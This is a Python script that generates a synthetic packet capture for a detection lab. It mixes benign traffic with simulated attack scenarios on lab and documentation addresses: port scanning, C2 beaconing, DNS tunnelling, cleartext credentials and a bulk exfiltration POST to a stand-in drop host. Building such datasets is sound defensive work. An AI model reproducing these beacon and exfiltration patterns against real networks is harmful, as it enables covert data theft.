"""Generate the lab capture: deterministic, synthetic, isolated-lab addresses only.

Writes traffic/lab-capture.pcap with benign traffic plus five scenarios on lab host
addresses (10.10.20.0/24) and documentation-range "external" addresses (RFC 5737):

  benign       DNS lookups, HTTP to an internal portal, TLS ClientHello with SNI
  S1 scan      10.10.20.23 SYN-scans 10.10.20.40 (internal discovery)         T1046
  S2 beacon    10.10.20.15 -> 198.51.100.77:8080 HTTP every ~60 s           T1071.001
  S3 dnstunnel 10.10.20.15 sends 40 long base32 TXT queries to *.t.exfil-lab.test  T1071.004 / T1048
  S4 cleartext 10.10.20.31 logs in to a legacy app with HTTP Basic auth       T1552 / T1040
  S5 exfil     10.10.20.15 POSTs 3 MB to 198.51.100.200                      T1048 / T1567

Pure Python (struct only), valid IPv4/TCP/UDP checksums, full TCP handshakes and teardown,
so Suricata and Zeek reassemble the streams like real traffic.
"""
from __future__ import annotations

import base64
import random
import struct
import sys
import zlib
from pathlib import Path

OUT = Path(__file__).with_name("lab-capture.pcap")
T0 = 1796806800.0  # 2026-12-09 09:00:00 UTC
MAC = {}


def mac(ip: str) -> bytes:
    if ip not in MAC:
        last = [int(x) for x in ip.split(".")]
        MAC[ip] = bytes([0x02, 0x00] + last)
    return MAC[ip]


GATEWAY_MAC = bytes.fromhex("02000a0a1401")


def ip2b(ip: str) -> bytes:
    return bytes(int(x) for x in ip.split("."))


def csum(data: bytes) -> int:
    if len(data) % 2:
        data += b"\0"
    s = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    return ~s & 0xFFFF


class Pcap:
    def __init__(self):
        self.frames: list[tuple[float, bytes]] = []
        self.ipid = 1000

    def _eth(self, src: str, dst: str, payload: bytes) -> bytes:
        def m(ip):
            return mac(ip) if ip.startswith("10.10.20.") else GATEWAY_MAC
        return m(dst) + m(src) + b"\x08\x00" + payload

    def _ip(self, src, dst, proto, payload, ttl=64):
        self.ipid = (self.ipid + 1) & 0xFFFF
        hdr = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(payload), self.ipid, 0x4000, ttl, proto, 0, ip2b(src), ip2b(dst))
        hdr = hdr[:10] + struct.pack("!H", csum(hdr)) + hdr[12:]
        return hdr + payload

    def tcp(self, t, src, sport, dst, dport, seq, ack, flags, payload=b"", win=64240):
        offs = 5 << 4
        hdr = struct.pack("!HHIIBBHHH", sport, dport, seq & 0xFFFFFFFF, ack & 0xFFFFFFFF, offs, flags, win, 0, 0)
        pseudo = ip2b(src) + ip2b(dst) + struct.pack("!BBH", 0, 6, len(hdr) + len(payload))
        c = csum(pseudo + hdr + payload)
        hdr = hdr[:16] + struct.pack("!H", c) + hdr[18:]
        self.frames.append((t, self._eth(src, dst, self._ip(src, dst, 6, hdr + payload))))

    def udp(self, t, src, sport, dst, dport, payload):
        hdr = struct.pack("!HHHH", sport, dport, 8 + len(payload), 0)
        pseudo = ip2b(src) + ip2b(dst) + struct.pack("!BBH", 0, 17, len(hdr) + len(payload))
        c = csum(pseudo + hdr + payload) or 0xFFFF
        hdr = hdr[:6] + struct.pack("!H", c)
        self.frames.append((t, self._eth(src, dst, self._ip(src, dst, 17, hdr + payload))))

    def write(self, path: Path):
        with open(path, "wb") as fh:
            fh.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
            for t, frame in sorted(self.frames, key=lambda x: x[0]):
                sec = int(t)
                usec = int(round((t - sec) * 1_000_000))
                if usec == 1_000_000:
                    sec, usec = sec + 1, 0
                fh.write(struct.pack("<IIII", sec, usec, len(frame), len(frame)))
                fh.write(frame)


SYN, ACK, PSH, FIN, RST = 0x02, 0x10, 0x08, 0x01, 0x04


def tcp_session(p: Pcap, t, c, cport, s, sport, request: bytes, response: bytes, rtt=0.004):
    """Full TCP session: handshake, request, response, FIN teardown. Returns end time."""
    rnd = random.Random(f"{c}{cport}{s}{sport}{t}")
    cs, ss = rnd.randrange(1, 2**31), rnd.randrange(1, 2**31)
    p.tcp(t, c, cport, s, sport, cs, 0, SYN)
    p.tcp(t + rtt, s, sport, c, cport, ss, cs + 1, SYN | ACK)
    p.tcp(t + rtt * 2, c, cport, s, sport, cs + 1, ss + 1, ACK)
    t += rtt * 2
    cs += 1
    ss += 1
    for n, i in enumerate(range(0, len(request), 1400), 1):
        seg = request[i:i + 1400]
        t += 0.0005
        p.tcp(t, c, cport, s, sport, cs, ss, PSH | ACK, seg)
        cs += len(seg)
        if n % 20 == 0:                       # receiver ACKs well inside its 64 KB window
            t += 0.0002
            p.tcp(t, s, sport, c, cport, ss, cs, ACK)
    t += rtt
    p.tcp(t, s, sport, c, cport, ss, cs, ACK)
    for n, i in enumerate(range(0, len(response), 1400), 1):
        seg = response[i:i + 1400]
        t += 0.0005
        p.tcp(t, s, sport, c, cport, ss, cs, PSH | ACK, seg)
        ss += len(seg)
        if n % 20 == 0:
            t += 0.0002
            p.tcp(t, c, cport, s, sport, cs, ss, ACK)
    t += rtt
    p.tcp(t, c, cport, s, sport, cs, ss, ACK)
    p.tcp(t + 0.001, c, cport, s, sport, cs, ss, FIN | ACK)
    p.tcp(t + 0.001 + rtt, s, sport, c, cport, ss, cs + 1, FIN | ACK)
    p.tcp(t + 0.001 + rtt * 2, c, cport, s, sport, cs + 1, ss + 1, ACK)
    return t + 0.002 + rtt * 2


def dns_name(name: str) -> bytes:
    return b"".join(bytes([len(l)]) + l.encode() for l in name.rstrip(".").split(".")) + b"\0"


def dns_query(qid: int, name: str, qtype: int) -> bytes:
    return struct.pack("!HHHHHH", qid, 0x0100, 1, 0, 0, 0) + dns_name(name) + struct.pack("!HH", qtype, 1)


def dns_response(qid: int, name: str, qtype: int, answer: bytes) -> bytes:
    hdr = struct.pack("!HHHHHH", qid, 0x8180, 1, 1, 0, 0)
    q = dns_name(name) + struct.pack("!HH", qtype, 1)
    rr = b"\xc0\x0c" + struct.pack("!HHIH", qtype, 1, 60, len(answer)) + answer
    return hdr + q + rr


def dns_lookup(p, t, client, name, qtype=1, answer=b"", resolver="10.10.20.2"):
    qid = (zlib.crc32(f"{client}|{name}|{t:.6f}".encode()) % 60000) + 1
    sport = 40000 + qid % 20000
    p.udp(t, client, sport, resolver, 53, dns_query(qid, name, qtype))
    p.udp(t + 0.012, resolver, 53, client, sport, dns_response(qid, name, qtype, answer))


def http_response(body: bytes, ctype="text/html") -> bytes:
    return (f"HTTP/1.1 200 OK\r\nServer: nginx\r\nContent-Type: {ctype}\r\nContent-Length: {len(body)}\r\n"
            "Connection: close\r\n\r\n").encode() + body


def tls_client_hello(sni: str) -> bytes:
    rnd = bytes(range(32))
    sni_b = sni.encode()
    sni_ext = struct.pack("!HHHBH", 0x0000, len(sni_b) + 5, len(sni_b) + 3, 0, len(sni_b)) + sni_b
    exts = sni_ext + struct.pack("!HHH", 0x000a, 4, 2) + b"\x00\x1d" + struct.pack("!HHB", 0x000b, 2, 1) + b"\x00"
    ciphers = b"\x13\x01\x13\x02\xc0\x2f\xc0\x30"
    body = b"\x03\x03" + rnd + b"\x00" + struct.pack("!H", len(ciphers)) + ciphers + b"\x01\x00" + struct.pack("!H", len(exts)) + exts
    hs = b"\x01" + struct.pack("!I", len(body))[1:] + body
    return b"\x16\x03\x01" + struct.pack("!H", len(hs)) + hs


def build() -> Pcap:
    random.seed(20261209)
    p = Pcap()
    t = T0
    # ---- benign background (whole capture) -------------------------------------------------
    bt = T0 + 3
    for i in range(30):
        bt += random.uniform(15, 70)
        dns_lookup(p, bt, "10.10.20.31", "intranet.lab.test", 1, ip2b("10.10.20.80"))
        tcp_session(p, bt + 0.05, "10.10.20.31", 50000 + i, "10.10.20.80", 80,
                    b"GET /news HTTP/1.1\r\nHost: intranet.lab.test\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edge/131.0\r\nAccept: text/html\r\n\r\n",
                    http_response(b"<html><body>portal news</body></html>"))
        if i % 3 == 0:
            dns_lookup(p, bt + 7, "10.10.20.15", "www.example.org", 1, ip2b("203.0.113.10"))
            tcp_session(p, bt + 7.05, "10.10.20.15", 51000 + i, "203.0.113.10", 443,
                        tls_client_hello("www.example.org"), b"\x16\x03\x03\x00\x04\x0e\x00\x00\x00")
    # ---- S1 internal SYN scan: 10.10.20.23 -> 10.10.20.40, 200 ports in ~8 s -----------
    t = T0 + 300
    open_ports = {22, 80, 135, 139, 445, 3389}
    ports = sorted(set(random.sample(range(1, 1025), 194)) | open_ports)
    for n, port in enumerate(ports):
        st = t + n * 0.04
        sp = 61000 + n
        p.tcp(st, "10.10.20.23", sp, "10.10.20.40", port, 1000 + n, 0, SYN, win=1024)
        if port in open_ports:
            p.tcp(st + 0.001, "10.10.20.40", port, "10.10.20.23", sp, 5000 + n, 1001 + n, SYN | ACK)
            p.tcp(st + 0.002, "10.10.20.23", sp, "10.10.20.40", port, 1001 + n, 0, RST)
        else:
            p.tcp(st + 0.001, "10.10.20.40", port, "10.10.20.23", sp, 0, 1001 + n, RST | ACK)
    # ---- S2 beacon: every 60 s +-3 s, 20 check-ins -----------------------------------------
    t = T0 + 420
    for n in range(20):
        bt = t + n * 60 + random.uniform(-3, 3)
        tcp_session(p, bt, "10.10.20.15", 52000 + n, "198.51.100.77", 8080,
                    b"GET /api/v2/check?id=WS07 HTTP/1.1\r\nHost: 198.51.100.77:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) LabBeacon/1.0\r\nAccept: */*\r\n\r\n",
                    http_response(b'{"task":"sleep"}', "application/json"))
    # ---- S3 DNS tunnelling: 40 TXT queries with long base32 labels -------------------------
    t = T0 + 900
    secret = ("lab-only payload " * 120).encode()
    chunks = base64.b32encode(secret).decode().lower().rstrip("=")
    for n in range(40):
        label = chunks[n * 52:(n + 1) * 52] or chunks[:52]
        name = f"{label}.{n:02d}.t.exfil-lab.test"
        dns_lookup(p, t + n * 1.5, "10.10.20.15", name, 16, b"\x02ok")
    # ---- S4 cleartext HTTP Basic auth to a legacy internal app -----------------------------
    t = T0 + 1020
    cred = base64.b64encode(b"svc_report:Winter2026!").decode()
    tcp_session(p, t, "10.10.20.31", 53001, "10.10.20.40", 80,
                f"GET /admin/reports HTTP/1.1\r\nHost: legacy-app.lab.test\r\nAuthorization: Basic {cred}\r\nUser-Agent: curl/8.5.0\r\n\r\n".encode(),
                http_response(b"<html>report list</html>"))
    # ---- S5 exfiltration: 3 MB POST to an external host ------------------------------------
    t = T0 + 1080
    body = random.randbytes(3 * 1024 * 1024)
    tcp_session(p, t, "10.10.20.15", 53500, "198.51.100.200", 80,
                b"POST /upload HTTP/1.1\r\nHost: files.drop-lab.test\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) LabBeacon/1.0\r\nContent-Type: application/octet-stream\r\nContent-Length: "
                + str(len(body)).encode() + b"\r\n\r\n" + body,
                http_response(b"stored", "text/plain"))
    return p


def main(out: Path = OUT) -> Path:
    p = build()
    p.write(out)
    return out


if __name__ == "__main__":
    path = main(Path(sys.argv[1]) if len(sys.argv) > 1 else OUT)
    print(f"wrote {path} ({path.stat().st_size} bytes)")
